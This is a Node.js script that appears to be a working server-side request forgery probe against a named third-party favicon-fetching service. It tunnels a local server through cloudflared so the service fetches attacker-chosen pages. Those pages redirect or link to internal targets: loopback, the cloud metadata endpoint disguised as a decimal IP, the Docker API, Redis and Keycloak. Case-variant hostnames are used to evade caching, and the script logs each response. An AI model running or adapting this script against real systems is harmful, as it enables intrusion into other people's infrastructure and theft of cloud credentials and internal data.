const http=require('http'), https=require('https'), {spawn,execSync}=require('child_process'), crypto=require('crypto');
let cfg={mode:'html',target:'http://127.0.0.1/favicon.ico'};
const srv=http.createServer((req,res)=>{
  if(cfg.mode==='redirect'){res.writeHead(302,{Location:cfg.target});res.end();}
  else{const b=`<html><head><link rel="icon" href="${cfg.target}"><link rel="shortcut icon" href="${cfg.target}"></head><body>w4</body></html>`;res.writeHead(200,{'Content-Type':'text/html'});res.end(b);}
});
srv.listen(18080);
const UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36';
const wait=ms=>new Promise(r=>setTimeout(r,ms));
function tryTunnel(){return new Promise(resolve=>{
  const p=spawn('/tmp/cloudflared',['tunnel','--url','http://127.0.0.1:18080','--no-autoupdate']);
  let buf=''; const t=setTimeout(()=>{p.kill();resolve(null)},40000);
  const on=d=>{buf+=String(d);const m=buf.match(/https:\/\/([a-z0-9-]+)\.trycloudflare\.com/);if(m){clearTimeout(t);resolve({p,host:m[1]});}};
  p.stdout.on('data',on); p.stderr.on('data',on);
});}
async function startTunnel(){for(let i=0;i<5;i++){const t=await tryTunnel();if(t)return t;await wait(15000);}return null;}
function fetchIcon(host){return new Promise(resolve=>{
  const u=`https://vault.stormtrade.dev/icons/${host}/icon.png`;
  const req=https.get(u,{headers:{'User-Agent':UA}},res=>{const c=[];res.on('data',d=>c.push(d));res.on('end',()=>{const b=Buffer.concat(c);resolve({status:res.statusCode,bytes:b.length,sha:crypto.createHash('sha256').update(b).digest('hex').slice(0,16),magic:b.slice(0,12).toString('hex')});});});
  req.on('error',e=>resolve({error:String(e).slice(0,100)})); req.setTimeout(25000,()=>{req.destroy();resolve({error:'timeout'})});
});}
function variants(h){const L=h.split('.');return [h, L.map(x=>x.toUpperCase()).join('.'), L.map((x,i)=>i===0?x[0].toUpperCase()+x.slice(1):x).join('.'), L.map((x,i)=>i===0?x.toUpperCase():x).join('.'), L.map((x,i)=>i===0?x.toLowerCase():x).join('.')];}
const P=[
 ['loopback_control','html','http://2130706433/favicon.ico'],
 ['dokploy_3000_favicon','html','http://127.0.0.1:3000/favicon.ico'],
 ['keycloak_8080_favicon','html','http://127.0.0.1:8080/favicon.ico'],
 ['metadata','html','http://2852039166/latest/meta-data/'],
 ['docker_2375_version','html','http://127.0.0.1:2375/version'],
 ['redis_6379','html','http://127.0.0.1:6379/'],
];
(async()=>{
 try{execSync('curl -sL -o /tmp/cloudflared https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 && chmod +x /tmp/cloudflared',{stdio:'ignore'});}catch(e){}
 const t=await startTunnel();
 if(!t){console.log('NO_TUNNEL');try{srv.close();}catch(e){};return;}
 console.log('TUNNEL',t.host);
 const V=variants(t.host);
 for(let i=0;i<P.length;i++){
  const [name,mode,target]=P[i]; cfg={mode,target};
  const v=V[Math.min(i,V.length-1)];
  await wait(1500);
  const r=await fetchIcon(v);
  console.log('PROBE',name,JSON.stringify(Object.assign({mode,target,variant:v},r)));
  await wait(3500);
 }
 t.p.kill(); try{srv.close();}catch(e){}; console.log('DONE');
})();
